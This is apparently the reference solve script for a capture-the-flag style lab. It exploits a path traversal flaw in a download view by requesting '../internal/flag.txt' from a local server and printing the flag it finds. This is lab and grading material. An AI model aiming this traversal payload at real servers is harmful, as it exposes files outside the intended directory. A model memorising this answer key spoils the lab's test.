#!/usr/bin/env python3
"""Reference exploit for lab 7 (Downloads).

Usage: python solve.py http://127.0.0.1:<port>

The download view joins the `file` query parameter onto DOCUMENTS_DIR with os.path.join and
opens the result, so `../internal/flag.txt` climbs out of /tmp/storage/documents/ into
/tmp/storage/internal/. (An absolute path also works: os.path.join drops the base directory.)
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import json
import re
import sys
import urllib.parse
import urllib.request


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    query = urllib.parse.urlencode({"file": "../internal/flag.txt"})
    body = urllib.request.urlopen(f"{base}/download/?{query}", timeout=10).read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", body)
    if not match:
        sys.exit("no flag in the downloaded file")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
